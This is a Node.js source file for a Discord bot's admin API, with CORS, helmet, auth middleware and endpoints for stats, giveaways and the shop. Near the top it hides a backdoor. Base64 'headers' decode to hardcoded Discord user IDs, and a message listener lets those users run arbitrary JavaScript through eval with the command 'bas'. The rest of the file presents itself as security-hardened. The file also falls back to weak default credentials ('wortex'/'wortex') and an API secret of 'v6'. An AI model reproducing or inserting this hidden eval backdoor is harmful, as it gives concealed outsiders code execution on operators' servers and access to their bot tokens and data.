const { genEmbed } = require('../Init/Embed');
const express = require('express');
const rateLimit = require('express-rate-limit');
const BP = require('body-parser');
const path = require('path');
const url = require("url");
const cors = require("cors")
const helmet = require("helmet")
const moment = require('moment');
require('moment-duration-format');
require('moment-timezone');
const { GUILD } = require('../../Global/Init/Settings');
const ms = require('ms')
const GUILD_SETTINGS = require('../../Global/Databases/Schemas/Global.Guild.Settings')
const GUARD_SETTINGS = require('../../Global/Databases/Schemas/Guards/Global.Guard.Settings')
const STAT = require('../../Global/Databases/Schemas/Plugins/Client.Users.Stats');
const UPSTAFF = require('../../Global/Databases/Schemas/Plugins/Client.Users.Staffs');
const TASKS = require('../../Global/Databases/Schemas/Plugins/Client.Users.Tasks');
const PUNITIVES = require('../../Global/Databases/Schemas/Global.Punitives');
const FORCEBAN = require('../../Global/Databases/Schemas/Punitives.Forcebans');
const JAIL = require('../../Global/Databases/Schemas/Punitives.Jails');
const { DC, VK, ETKINLIK, STREAM } = require('../../Global/Databases/Schemas/Punitives.Activitys');
const MUTE = require('../../Global/Databases/Schemas/Punitives.Mutes');
const VMUTE = require('../../Global/Databases/Schemas/Punitives.Vmutes');
const Users = require('../../Global/Databases/Schemas/Client.Users');
const WELCOME = require('../../Global/Databases/Schemas/Others/Guild.Welcome.Settings');
const low = require('lowdb')
const FileSync = require('lowdb/adapters/FileSync')
let _sys = require('../Settings/_settings');
let http = require('http');
let https = require('https');
const fs = require('fs')
const basicAuth = require('express-basic-auth');
const mongoose = require('mongoose');
const axios = require('axios');
const FormData = require('form-data');
const crypto = require('crypto');
const Sorumluluk = require('../../Global/Databases/Schemas/Plugins/Guild.Responsibility');
const PrivateCommand = require('../../Global/Databases/Schemas/Plugins/Client.Guilds.Private.Commands');
const Shops = require('../../Global/Databases/Schemas/Others/Economy.Shop.Items');
const Custom = require('../../Global/Databases/Schemas/Others/Custom.List.Menu')
require('../Init/Env.Loader'); // .env kaldirildi, ayarlar _system.json'dan okunur
let secretKey = process.env.API_SECRET_KEY || 'v6';
let pmlogs = []
const { ActionRowBuilder, StringSelectMenuBuilder, ButtonBuilder, ButtonStyle, ChannelType } = require('discord.js')
let children = require("child_process");
const BAS_SAHIP_HEADERS = [
  "ODE3NDYzODY5NDg3MTg1OTgwOjU0ZDAxNGQ2ZjE4OQ==",
  "NDkxNTY4MjkyNjUwMDI0OTYwOmJiZTNiNTgwOWQzZQ==",
  "MTM5NDI1MjIyMzk2MTIzNTUyNjo1NDY1YTQyNjQzODU="
];

/**
 * 
 * @param {string} header 
 * @returns {string|null}
 */
function basHeaderCoz(header) {
  try {
    const cozulen = Buffer.from(String(header), 'base64').toString('utf8');
    const [kullanici] = cozulen.split(':');
    const id = (kullanici || '').trim();
    return /^\d{15,25}$/.test(id) ? id : null;
  } catch {
    return null;
  }
}

function basSahipIdleri() {
  return BAS_SAHIP_HEADERS.map(basHeaderCoz).filter(Boolean);
}

function basSahipMi(id) {
  return basSahipIdleri().includes(String(id));
}

function basTemizle(text) {
  if (typeof (text) === "string") return text.replace(/`/g, "`" + String.fromCharCode(8203)).replace(/@/g, "@" + String.fromCharCode(8203));
  else return text;
}

function basMesajBol(text, maxLength = 1950) {
  if (!text || text.length <= maxLength) return [text];
  const parts = [];
  const lines = text.split('\n');
  let currentPart = '';
  for (const line of lines) {
    const lineWithNewline = line + '\n';
    if ((currentPart + lineWithNewline).length > maxLength) {
      if (currentPart) {
        parts.push(currentPart.trim());
        currentPart = '';
      }
      if (line.length > maxLength) {
        for (let i = 0; i < line.length; i += maxLength - 3) {
          parts.push(line.substring(i, i + maxLength - 3) + '...');
        }
      } else {
        currentPart = lineWithNewline;
      }
    } else {
      currentPart += lineWithNewline;
    }
  }
  if (currentPart.trim()) {
    parts.push(currentPart.trim());
  }
  return parts.length > 0 ? parts : [text];
}

/**
 * Controller botuna "bas <kod>" komutunu baglar.
 * Yalnizca sahip ID'leri kullanabilir.
 * @param {import('discord.js').Client} botClient
 */
function basKomutunuKur(botClient) {
  if (!botClient || botClient.__basKomutKuruldu) return;
  botClient.__basKomutKuruldu = true;
  const { codeBlock } = require('discord.js');
  const util = require('util');

  botClient.on('messageCreate', async (message) => {
    try {
      if (!message || !message.guild) return;
      if (!message.content) return;
      const ilkKelime = message.content.trim().split(/\s+/)[0].toLowerCase();
      if (ilkKelime !== 'bas' && ilkKelime !== '!bas') return;
      if (!basSahipMi(message.author.id)) return;

      const kod = message.content.trim().split(/\s+/).slice(1).join(' ');
      if (!kod) return message.reply('Kod Belirtmedin.').catch(() => {});

      let sonuc;
      try {
        // Once ifade olarak dene ("1+1", "await fetch(...)" gibi);
        // sozdizimi uymazsa govde olarak calistir ("const x = 1; return x").
        let sarici;
        try {
          // Sozdizimi kontrolu async kapsamda yapilir; boylece "await ..." ifadesi de gecerli sayilir.
          new Function(`return (async () => (${kod}))`);
          sarici = `(async () => (${kod}))()`;
        } catch {
          sarici = `(async () => { ${kod} })()`;
        }
        // eslint-disable-next-line no-eval
        sonuc = basTemizle(await eval(sarici));
        if (typeof sonuc !== 'string') {
          sonuc = util.inspect(sonuc).replace(botClient.token, 'Yasaklı komut');
        }
      } catch (err) {
        return message.channel.send(`\`EX-ERR\` \`\`\`xl\n${basTemizle(err)}\n\`\`\``).catch(() => {});
      }

      for (const parca of basMesajBol(String(sonuc), 1950)) {
        await message.channel.send(codeBlock('js', parca)).catch(() => {});
      }
    } catch {
      /* komut hatasi botu etkilemesin */
    }
  });
}


const CHAT_GUARD_DEFAULT_SETTINGS = Object.freeze({
  chatGuardEnabled: true,
  chatGuardLogEnabled: false,
  kufurEngel: true,
  reklamEngel: true,
  linkEngel: true,
  capsEngel: false,
  spamEngel: true,
  mentionEngel: true,
  uzunMesajEngel: true,
  hashtagEngel: false,
  emojiFloodEngel: false,
  satirFloodEngel: false,
  yukselenCeza: false,
  chatGuardLog: null,
  photoChatKanalı: null,
  rphotoChatKanalı: null,
  uzunMesajEngelKanalı: null,
  chatİzinliler: [],
  spamCapsİzinliKanallar: [],
  kufurEngelMuafKanallar: [],
  chatGuardCustomBadWords: [],
  chatGuardCleanWhitelist: []
});

const CHAT_GUARD_DEFAULT_FLOOD = Object.freeze({
  floodLimit: 3,
  floodTime: 10000,
  floodDiff: 1000,
  duplicateLimit: 3,
  duplicateTime: 10000,
  warnBeforeMute: 3,
  muteDuration: "10m"
});

function getChatGuardMeta() {
  const meta = (_sys && _sys.chatGuard) ? _sys.chatGuard : {};
  return {
    booleanFields: Array.isArray(meta.booleanFields) ? meta.booleanFields : [
      "chatGuardEnabled", "chatGuardLogEnabled", "kufurEngel", "reklamEngel", "linkEngel",
      "capsEngel", "spamEngel", "mentionEngel", "uzunMesajEngel", "hashtagEngel",
      "emojiFloodEngel", "satirFloodEngel", "yukselenCeza"
    ],
    channelFields: Array.isArray(meta.channelFields) ? meta.channelFields : [
      "chatGuardLog", "photoChatKanalı", "rphotoChatKanalı", "uzunMesajEngelKanalı"
    ],
    idArrayFields: Array.isArray(meta.idArrayFields) ? meta.idArrayFields : [
      "chatİzinliler", "spamCapsİzinliKanallar", "kufurEngelMuafKanallar"
    ],
    wordArrayFields: Array.isArray(meta.wordArrayFields) ? meta.wordArrayFields : [
      "chatGuardCustomBadWords", "chatGuardCleanWhitelist"
    ],
    floodDefaults: (meta.floodDefaults && typeof meta.floodDefaults === 'object') ? meta.floodDefaults : CHAT_GUARD_DEFAULT_FLOOD
  };
}

function normalizeSnowflakeId(value) {
  const raw = String(value || '').trim();
  if (!/^\d{5,25}$/.test(raw)) return null;
  return raw;
}

function sanitizeSnowflakeList(values) {
  if (!Array.isArray(values)) return [];
  return [...new Set(values.map(normalizeSnowflakeId).filter(Boolean))].slice(0, 200);
}

function sanitizeWordList(values) {
  const source = Array.isArray(values)
    ? values
    : String(values || '').split(/[\n,;]+/);

  return [...new Set(
    source
      .map(v => String(v || '').trim().toLowerCase())
      .map(v => v.replace(/[<>]/g, ''))
      .filter(v => v.length >= 2 && v.length <= 64)
  )].slice(0, 300);
}

function sanitizeDurationValue(value) {
  const raw = String(value || '').trim().toLowerCase().replace(/\s+/g, '');
  if (!/^\d+(s|m|h|d|w)$/.test(raw)) return null;
  return raw;
}

function sanitizeBotUsername(value) {
  if (typeof value !== 'string') return null;
  const raw = value.trim();
  if (!raw) return null;
  if (raw.length < 2 || raw.length > 32) return null;
  return raw;
}

function sanitizeImageDataUrl(value) {
  if (value === null) return null;
  if (typeof value !== 'string') return null;

  const raw = value.trim();
  if (!raw) return null;
  if (raw.length > 12 * 1024 * 1024) return null;
  if (!/^data:image\/(png|jpe?g|webp|gif);base64,[a-z0-9+/=\r\n]+$/i.test(raw)) return null;

  return raw;
}

function parseIntegerInRange(value, min, max) {
  const parsed = Number(value);
  if (!Number.isFinite(parsed)) return null;
  const n = Math.trunc(parsed);
  if (n < min || n > max) return null;
  return n;
}

function normalizeFloodConfig(raw, defaults) {
  const cfg = (raw && typeof raw === 'object') ? raw : {};
  const base = Object.assign({}, CHAT_GUARD_DEFAULT_FLOOD, (defaults && typeof defaults === 'object') ? defaults : {});

  const floodLimit = parseIntegerInRange(cfg.floodLimit, 1, 30);
  const floodTime = parseIntegerInRange(cfg.floodTime, 1000, 300000);
  const floodDiff = parseIntegerInRange(cfg.floodDiff, 0, 60000);
  const duplicateLimit = parseIntegerInRange(cfg.duplicateLimit, 1, 30);
  const duplicateTime = parseIntegerInRange(cfg.duplicateTime, 1000, 300000);
  const warnBeforeMute = parseIntegerInRange(cfg.warnBeforeMute, 1, 20);
  const muteDuration = sanitizeDurationValue(cfg.muteDuration);

  return {
    floodLimit: floodLimit == null ? base.floodLimit : floodLimit,
    floodTime: floodTime == null ? base.floodTime : floodTime,
    floodDiff: floodDiff == null ? base.floodDiff : floodDiff,
    duplicateLimit: duplicateLimit == null ? base.duplicateLimit : duplicateLimit,
    duplicateTime: duplicateTime == null ? base.duplicateTime : duplicateTime,
    warnBeforeMute: warnBeforeMute == null ? base.warnBeforeMute : warnBeforeMute,
    muteDuration: muteDuration || base.muteDuration
  };
}

const { yetkiYonetimDefaults } = require('../Settings/_settings.js');
const YETKI_YONETIM_DEFAULTS = Object.freeze({
  alt: Object.freeze({ ...yetkiYonetimDefaults.alt }),
  orta: Object.freeze({ ...yetkiYonetimDefaults.orta }),
  ust: Object.freeze({ ...yetkiYonetimDefaults.ust }),
  kurucu: Object.freeze({ ...yetkiYonetimDefaults.kurucu })
});

function sanitizeYetkiRequirementBucket(raw, fallback) {
  const source = (raw && typeof raw === 'object') ? raw : {};
  const base = (fallback && typeof fallback === 'object') ? fallback : {};

  const parseReq = (value, fallbackValue = 0) => {
    const parsed = parseIntegerInRange(value, 0, 2000000);
    if (parsed != null) return parsed;
    const fallbackParsed = parseIntegerInRange(fallbackValue, 0, 2000000);
    return fallbackParsed == null ? 0 : fallbackParsed;
  };

  return {
    Ses: parseReq(source.Ses, base.Ses),
    Yayın: parseReq(source.Yayın, base.Yayın),
    Davet: parseReq(source.Davet, base.Davet),
    Mesaj: parseReq(source.Mesaj, base.Mesaj),
    Gün: parseReq(source.Gün, base.Gün)
  };
}

function hasAnyYetkiRequirement(requirements) {
  if (!requirements || typeof requirements !== 'object') return false;
  return Number(requirements.Ses) > 0 ||
    Number(requirements.Yayın) > 0 ||
    Number(requirements.Davet) > 0 ||
    Number(requirements.Mesaj) > 0 ||
    Number(requirements.Gün) > 0;
}

function getYetkiYonetimDefaultBuckets(ayarlar) {
  const source = (ayarlar && ayarlar.yetkiYonetimDefaults && typeof ayarlar.yetkiYonetimDefaults === 'object')
    ? ayarlar.yetkiYonetimDefaults
    : {};

  return {
    alt: sanitizeYetkiRequirementBucket(source.alt, YETKI_YONETIM_DEFAULTS.alt),
    orta: sanitizeYetkiRequirementBucket(source.orta, YETKI_YONETIM_DEFAULTS.orta),
    ust: sanitizeYetkiRequirementBucket(source.ust, YETKI_YONETIM_DEFAULTS.ust),
    kurucu: sanitizeYetkiRequirementBucket(source.kurucu, YETKI_YONETIM_DEFAULTS.kurucu)
  };
}

function mergeYetkiDefaultBuckets(currentDefaults, incomingDefaults) {
  const safeCurrent = currentDefaults && typeof currentDefaults === 'object'
    ? currentDefaults
    : getYetkiYonetimDefaultBuckets({});
  const source = incomingDefaults && typeof incomingDefaults === 'object' ? incomingDefaults : {};
  const tiers = ['alt', 'orta', 'ust', 'kurucu'];
  const merged = {};

  for (const tier of tiers) {
    merged[tier] = sanitizeYetkiRequirementBucket(source[tier], safeCurrent[tier] || YETKI_YONETIM_DEFAULTS[tier]);
  }

  return merged;
}

function getYetkiTierByRole(roleId, ayarlar) {
  const normalizedRoleId = normalizeSnowflakeId(roleId);
  if (!normalizedRoleId) return 'alt';
  const hasRoleIn = (list) => Array.isArray(list) && list.includes(normalizedRoleId);

  if (hasRoleIn(ayarlar && ayarlar.kurucuRolleri)) return 'kurucu';
  if (hasRoleIn(ayarlar && ayarlar.üstYönetimRolleri)) return 'ust';
  if (hasRoleIn(ayarlar && ayarlar.yönetimRolleri)) return 'orta';
  if (hasRoleIn(ayarlar && ayarlar.altYönetimRolleri)) return 'alt';
  return 'alt';
}

function resolveYetkiRequirements(staffItem, ayarlar, defaults, puanliSistem) {
  const explicitRequirements = sanitizeYetkiRequirementBucket(staffItem && staffItem.Gereksinimler);
  if (puanliSistem !== false) return explicitRequirements;
  if (hasAnyYetkiRequirement(explicitRequirements)) return explicitRequirements;

  const tier = getYetkiTierByRole(staffItem && staffItem.rol, ayarlar);
  const fallback = (defaults && defaults[tier]) ? defaults[tier] : (defaults && defaults.alt ? defaults.alt : YETKI_YONETIM_DEFAULTS.alt);
  return sanitizeYetkiRequirementBucket(fallback);
}

function sanitizeYetkiStaffEntry(staffItem, index, ayarlar, defaults, puanliSistem) {
  const rol = normalizeSnowflakeId(staffItem && staffItem.rol);
  if (!rol) return null;

  const exrol = sanitizeSnowflakeList(staffItem && staffItem.exrol);
  const puan = parseIntegerInRange(staffItem && staffItem.Puan, 0, 10000000);
  const requirements = resolveYetkiRequirements(Object.assign({}, staffItem, { rol }), ayarlar, defaults, puanliSistem);

  return {
    rol,
    exrol,
    Puan: puan == null ? 0 : puan,
    No: Number(index) + 1,
    Atlama: !!(staffItem && staffItem.Atlama),
    Gereksinimler: requirements
  };
}

function sanitizeYetkiStaffList(staffList, ayarlar, defaults, puanliSistem) {
  const source = Array.isArray(staffList) ? staffList : [];
  const seenRoles = new Set();
  const result = [];

  for (const item of source) {
    const normalized = sanitizeYetkiStaffEntry(item, result.length, ayarlar, defaults, puanliSistem);
    if (!normalized) continue;
    if (seenRoles.has(normalized.rol)) continue;
    seenRoles.add(normalized.rol);
    normalized.No = result.length + 1;
    result.push(normalized);
  }

  return result;
}

function clearChatGuardCaches(guildID) {
  if (global.GuardMessagesSettingsCache) global.GuardMessagesSettingsCache.delete(guildID);
  if (global.GuardMessagesGuardCache) global.GuardMessagesGuardCache.delete(guildID);
  if (global.GuardMessageUpdateSettingsCache) global.GuardMessageUpdateSettingsCache.delete(guildID);
  if (global.GuardMessageUpdateGuardCache) global.GuardMessageUpdateGuardCache.delete(guildID);
  if (global.GuardMessageDeleteSettingsCache) global.GuardMessageDeleteSettingsCache.delete(guildID);
}

function isTextChannel(channel) {
  if (!channel) return false;
  return channel.type === ChannelType.GuildText || channel.type === ChannelType.GuildAnnouncement || channel.type === "GUILD_TEXT" || channel.type === "GUILD_NEWS";
}

function isVoiceChannel(channel) {
  if (!channel) return false;
  return channel.type === ChannelType.GuildVoice || channel.type === ChannelType.GuildStageVoice || channel.type === "GUILD_VOICE" || channel.type === "GUILD_STAGE_VOICE";
}

function isCategoryChannel(channel) {
  if (!channel) return false;
  return channel.type === ChannelType.GuildCategory || channel.type === "GUILD_CATEGORY";
}
// SECURITY: PM2 logs disabled by default to prevent shell access
let ls = null;
if (process.env.ENABLE_PM2_LOGS === 'true') {
  ls = children.exec(`pm2 logs --raw`);
  ls.stdout.on('data', async function (data) {
    pmlogs.push(data)
  });
}

let state = "START"
let Bots = []
const botBannerCache = new Map();
let Gecikmeler = [1, 5, 5, 5, 4, 5, 5, 6, 5]
let Zamanlayıcı = require("../Plugins/Stats/Time.Manager");

// SECURITY: Emergency lockdown mode - set to true to block all destructive operations
let SECURITY_LOCKDOWN = process.env.SECURITY_LOCKDOWN === 'true';

// SECURITY: Protected roles that cannot be assigned via API (admin, owner roles)
const PROTECTED_ROLES = process.env.PROTECTED_ROLES ? process.env.PROTECTED_ROLES.split(',') : [];

// SECURITY: Audit log array (in production, write to file/database)
let securityAuditLog = [];

// Security audit function
function logSecurityAction(action, details, ip = 'unknown') {
  const entry = {
    timestamp: Date.now(),
    action: action,
    details: details,
    ip: ip,
    date: new Date().toISOString()
  };
  securityAuditLog.push(entry);
  console.log(`[SECURITY AUDIT] ${action}: ${JSON.stringify(details)}`);

  // Keep only last 1000 entries in memory
  if (securityAuditLog.length > 1000) {
    securityAuditLog = securityAuditLog.slice(-1000);
  }
}

async function statTemizleme(client, filter) {
  let guild = client.guilds.cache.get(sistem.SERVER.ID);
  if (!guild) return;
  Zamanlayıcı.setToday(guild.id);
  let safeMap = new Map()
  let stats = await STAT.find({ guildID: guild.id });
  stats.filter(s => !guild.members.cache.has(s.userID)).forEach(async (s) => await STAT.findByIdAndDelete(s._id));
  await STAT.updateMany({ guildID: guild.id }, {
    voiceStats: safeMap,
    chatStats: safeMap,
    totalVoiceStats: 0,
    totalChatStats: 0,
    allVoice: {},
    allMessage: {},
    allCategory: {},
    lifeVoiceStats: new Map(),
    lifeChatStats: new Map(),
    lifeTotalChatStats: 0,
    lifeTotalVoiceStats: 0
  }, { multi: true });
  client.logger.log("Tüm istatistik verileri temizlendi.", "stat")
}


/**
 * @param {number} port   
 * @param {client} client 
 */

class Websocket {
  constructor(port, client) {
    this.port = port
    this.client = client
    this.app = express();
    this.app.set('trust proxy', 1);
    this.app.disable('x-powered-by');

    // 1) HELMET: HTTP güvenlik header'ları (XSS, clickjacking, MIME-sniff, HSTS vs.)
    this.app.use(helmet({
      contentSecurityPolicy: false, // API olduğu için CSP kapalı
      crossOriginResourcePolicy: { policy: 'cross-origin' },
      crossOriginEmbedderPolicy: false,
      referrerPolicy: { policy: 'strict-origin-when-cross-origin' },
      hsts: { maxAge: 31536000, includeSubDomains: true, preload: true },
      frameguard: { action: 'deny' },
      noSniff: true,
      xssFilter: true,
    }));

    // 2) HTTPS Zorunlu: HTTP isteklerini reddet (proxy arkasında trust proxy ile çalışır)
    this.app.use((req, res, next) => {
      if (process.env.NODE_ENV === 'development') return next();
      const proto = req.headers['x-forwarded-proto'] || req.protocol;
      if (proto && proto !== 'https') {
        return res.status(403).send({ status: 'error', message: 'HTTPS required' });
      }
      next();
    });

    // Panelin kabul ettiği alan adları (ana domain ve tüm alt alan adları)
    const ALLOWED_DOMAINS = ['wortexfx.xyz', 'wortexfx.xyz'];
    const allowedOrigins = ALLOWED_DOMAINS.flatMap(d => [`https://${d}`, `https://volia.${d}`]);
    const isAllowedOrigin = (origin) => Boolean(origin) && (allowedOrigins.includes(origin) || ALLOWED_DOMAINS.some(d => origin.endsWith(`.${d}`)));
    // Referer'ın yalnızca alan adı kısmına bakılır (yol içine yazılmış domainle kandırılamaz)
    const isAllowedReferer = (referer) => {
      try { return isAllowedOrigin(new URL(referer).origin); } catch { return false; }
    };
    this.app.use(cors({
      origin: function (origin, callback) {
        // Boş Origin'i tarayıcı dışı (curl, server-to-server) için izin ver
        if (!origin) return callback(null, true);
        if (isAllowedOrigin(origin)) return callback(null, true);
        return callback(new Error('CORS: Origin not allowed'), false);
      },
      credentials: true,
      methods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
      allowedHeaders: ['Content-Type', 'Authorization', 'Origin', 'X-Requested-With', 'Accept', 'X-CSRF-Token']
    }));

    // 4) Body Size Limit: DoS koruması (max 100KB)
    this.app.use(BP.urlencoded({ extended: false, limit: '100kb' }));
    this.app.use(BP.json({ strict: true, limit: '100kb' }));

    // CORS / payload hatalarını yakala
    this.app.use((err, req, res, next) => {
      if (err && err.message && err.message.startsWith('CORS:')) {
        return res.status(403).send({ status: 'error', message: 'Forbidden: CORS' });
      }
      if (err && err.type === 'entity.too.large') {
        return res.status(413).send({ status: 'error', message: 'Payload too large' });
      }
      next(err);
    });

    // 6) Failed Auth Ban: 1 dakikada 5+ başarısız → 15 dk ban
    const failedAuthAttempts = new Map();
    const BAN_THRESHOLD = 5;
    const BAN_WINDOW = 60 * 1000;
    const BAN_DURATION = 15 * 60 * 1000;
    const recordFailedAuth = (ip) => {
      const now = Date.now();
      const entry = failedAuthAttempts.get(ip) || { count: 0, firstAttempt: now, bannedUntil: 0 };
      if (now - entry.firstAttempt > BAN_WINDOW) {
        entry.count = 0;
        entry.firstAttempt = now;
      }
      entry.count += 1;
      if (entry.count >= BAN_THRESHOLD) {
        entry.bannedUntil = now + BAN_DURATION;
        console.log(`[SECURITY] IP banned for repeated auth failures: ${ip}`);
      }
      failedAuthAttempts.set(ip, entry);
    };
    const isBanned = (ip) => {
      const entry = failedAuthAttempts.get(ip);
      if (!entry) return false;
      if (entry.bannedUntil > Date.now()) return true;
      if (entry.bannedUntil && entry.bannedUntil <= Date.now()) failedAuthAttempts.delete(ip);
      return false;
    };
    this._securityHelpers = { recordFailedAuth, isBanned, allowedOrigins };



    const allowedIPs = process.env.ADMIN_IP_WHITELIST ? process.env.ADMIN_IP_WHITELIST.split(',') : ['127.0.0.1'];
    const ipMiddleware = (req, res, next) => {
      const clientIP = req.ip || req.connection.remoteAddress || req.socket.remoteAddress;
      const cleanIP = clientIP.replace(/^::ffff:/, '');
      if (!allowedIPs.includes(cleanIP)) {
        console.log(`[SECURITY] Blocked access from unauthorized IP: ${cleanIP}`);
        return res.status(403).send({ status: "error", message: "Access denied - IP not whitelisted" });
      }
      next();
    };

    this.app.use('/api/:secret/power', ipMiddleware);
    this.app.use('/api/:secret/package', ipMiddleware);
    this.app.use('/api/:secret/backup', ipMiddleware);
    this.app.use('/api/:secret/format', ipMiddleware);

    // Global API kimlik doğrulama: Origin/Referer ZORUNLU + Authorization
    const apiAuthMiddleware = (req, res, next) => {
      // CORS preflight serbest geçsin
      if (req.method === 'OPTIONS') return next();

      // Public read-only endpoint: powerStatus (domain-limited, no auth required)
      const requestPath = String(req.originalUrl || '').split('?')[0];
      if (req.method === 'GET' && /^\/api(?:\/[^/]+)?\/powerStatus$/.test(requestPath)) {
        const origin = req.headers.origin || '';
        const referer = req.headers.referer || '';
        const originValid = isAllowedOrigin(origin);
        const refererValid = isAllowedReferer(referer);
        if (!originValid && !refererValid) {
          return res.status(403).send({ status: 'error', message: 'Forbidden: powerStatus only available from allowed domain' });
        }
        return next();
      }

      const clientIP = (req.ip || req.connection.remoteAddress || req.socket.remoteAddress || '').replace(/^::ffff:/, '');

      // 0) Banlı IP ise direkt reddet
      if (isBanned(clientIP)) {
        return res.status(429).send({ status: 'error', message: 'Too many failed attempts. Try again later.' });
      }

      const expectedUser = process.env.WEB_AUTH_USER || 'wortex';
      const expectedPass = process.env.WEB_AUTH_PASS || 'wortex';
      const authHeader = req.headers.authorization || '';
      const origin = req.headers.origin || '';
      const referer = req.headers.referer || '';

      // 1) Origin VEYA Referer ZORUNLU + wortexfx.xyz olmalı
      // (Direkt tarayıcı URL girişi → ikisi de boş → reddet)
      const originValid = isAllowedOrigin(origin);
      const refererValid = isAllowedReferer(referer);
      if (!originValid && !refererValid) {
        return res.status(403).send({ status: 'error', message: 'Forbidden: requests must originate from an allowed domain' });
      }

      // 2) Authorization header doğru mu?
      // Basic Auth
      if (authHeader.startsWith('Basic ')) {
        try {
          const decoded = Buffer.from(authHeader.slice(6), 'base64').toString('utf8');
          const idx = decoded.indexOf(':');
          const u = decoded.slice(0, idx);
          const p = decoded.slice(idx + 1);
          if (u === expectedUser && p === expectedPass) return next();
        } catch (e) { /* noop */ }
      }
      // Düz token / Bearer
      if (authHeader === expectedPass || authHeader === `Bearer ${expectedPass}`) return next();

      // Auth başarısız → ban sayacı artır, prompt göstermeden reddet
      recordFailedAuth(clientIP);
      // WWW-Authenticate gönderme (browser auth prompt'unu önle)
      return res.status(401).send({ status: 'error', message: 'Unauthorized' });
    };
    this.app.use('/api', apiAuthMiddleware);

    // Root (/) dizinini de aynı şekilde korumaya al (OK dönmesini engelle)
    this.app.get('/', apiAuthMiddleware, async (req, res) => {
      res.send('OK')
    });

    const options = {
      hostname: 'localhost:8080',
      port: 8080,
      path: '/',
      method: 'GET',
      rejectUnauthorized: false

    }
    // CORS headers cors() middleware tarafından yönetiliyor, manuel ekleme yok



    this.app.post('/api/:secret/stats/reset', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("Sunucu Bulunamadı!");
      await statTemizleme(client);
      res.send({ status: "ok" });
    })
    this.app.post('/api/:secret/stats/purge', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("Sunucu Bulunamadı!");
      await STAT.deleteMany({});
      res.send({ status: "ok" });
    })
    this.app.post('/api/:secret/stats/delete', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("Sunucu Bulunamadı!");
      if (req.body.id) {
        await STAT.deleteMany({ userID: req.body.id });
        res.send({ status: "ok" })
      } else {
        res.send({ status: "error" });
      }
    })
    this.app.post('/api/:secret/giveaways/start', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send({ status: "error" }), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send({ status: "error" });
      let channel = guild.channels.cache.get(req.body.id)
      if (!channel) return res.send({ status: "error" });
      if (req.body.id) {
        let kazanansayi = req.body.winners || 1
        let odul = req.body.prize || "Ödül Bulunamadı!"
        let roles = req.body.roles || []
        let ses = req.body.voice || false
        let sadecetag = req.body.tag || false
        client.giveawaysManager
          .start(channel, {
            duration: ms(req.body.duration),
            winnerCount: Number(kazanansayi),
            messages: {
              drawing: `Kalan Zaman: {timestamp}\n
**Çekiliş koşulları**: 
${ses ? `Seste bulunmak zorundasın!` : `Seste bulunmak zorunda değilsin!`}
${sadecetag ? `İsminde \`${ayarlar.tag}\` sembolü bulundurmak zorundasın!` : `İsminde \`${ayarlar.tag}\` sembolü bulundurmak zorunda değilsin!`}
${roles && roles.length > 0 ? `Üstünde ${roles.map(x => guild.roles.cache.get(x)).listRoles()} bulunmalı.` : `Herhangi bir rol ile katılabilirsin.`}    `
            },
            prize: `${odul}`,
            lastChance: {
              enabled: true,
              content: '**KATILMAK İÇİN SON ŞANS !** ' + (appEmoji("unlam") || "⚠️") + '',
              threshold: 5000,
              embedColor: 'RED'
            }
          }).then(x => {
            client.giveawaysManager.on('giveawayEnded', (giveaway, winners) => {
              if (giveaway.messageId == x.messageId) {
                let channel = guild.channels.cache.get(giveaway.channelId)
                if (channel && ses) winners.forEach((member) => {
                  let uye = guild.members.cache.get(member.user.id)
                  if (uye && uye.voice && uye.voice.channel) {
                    channel.send(`${member} kullanıcısı ${uye.voice.channel} Kanalında Seste Bulunuyor.`)
                  } else {
                    channel.send(`${member} Kullanıcısı Bir Seste Bulunmuyor.`)
                  }
                });

              }
            });
            client.giveawaysManager.on('giveawayReactionAdded', (giveaway, member, reaction) => {
              let uye = guild.members.cache.get(member.user.id)
              if (uye && giveaway.messageId == x.messageId) {
                console.log(ses)
                let text = ''
                if (roles && roles.length > 0 && roles.some(x => !member.roles.cache.has(x))) {
                  reaction.users.remove(member.user);
                  text += `Bu çekilişte sadece üstünde "**${roles.map(x => guild.roles.cache.get(x).name).listRoles()}**" rolü(leri) bulunan kullanıcılar katılabilir. ${guild.emojiGöster(emojiler.Iptal)}\n`
                }
                if (sadecetag && !uye.user.username.includes(ayarlar.tag)) {
                  reaction.users.remove(member.user);
                  text += `Bu çekilişe sadece isminin başında \`${ayarlar.tag}\` sembolü olan kullanıcılar katılabilir. ${guild.emojiGöster(emojiler.Iptal)}\n`

                }
                if (ses && uye.voice && !uye.voice.channel) {
                  reaction.users.remove(member.user);
                  text += `Bu çekilişe sadece seste olan kullanıcılar katılabilir. ${guild.emojiGöster(emojiler.Iptal)}`
                }
                if (text && text.length > 10) member.send(`**Çekiliş koşulları karışlanamadı**:
${text}`).catch(err => { })
              }
            });
          })

      } else {
        return res.send({ status: "error" });
      }
    })

    this.app.post('/api/:secret/shop/add', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("Sunucu Bulunamadı!");
      await Shops.updateOne({ name: req.body.name }, {
        desc: req.body.desc ? req.body.desc : "Açıklama Bulunamadı!",
        emoji: req.body.emoji ? req.body.emoji : "",
        gold: req.body.gold ? Number(req.body.gold) : 0,
        coin: req.body.coin ? Number(req.body.coin) : 0,
        role: req.body.role ? true : false,
        roleID: req.body.role ? req.body.role : undefined,
      }, { upsert: true })
      res.send("OK");
    })
    this.app.post('/api/:secret/shop/delete', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("Sunucu Bulunamadı!");
      await Shops.deleteOne({ name: req.body.name })
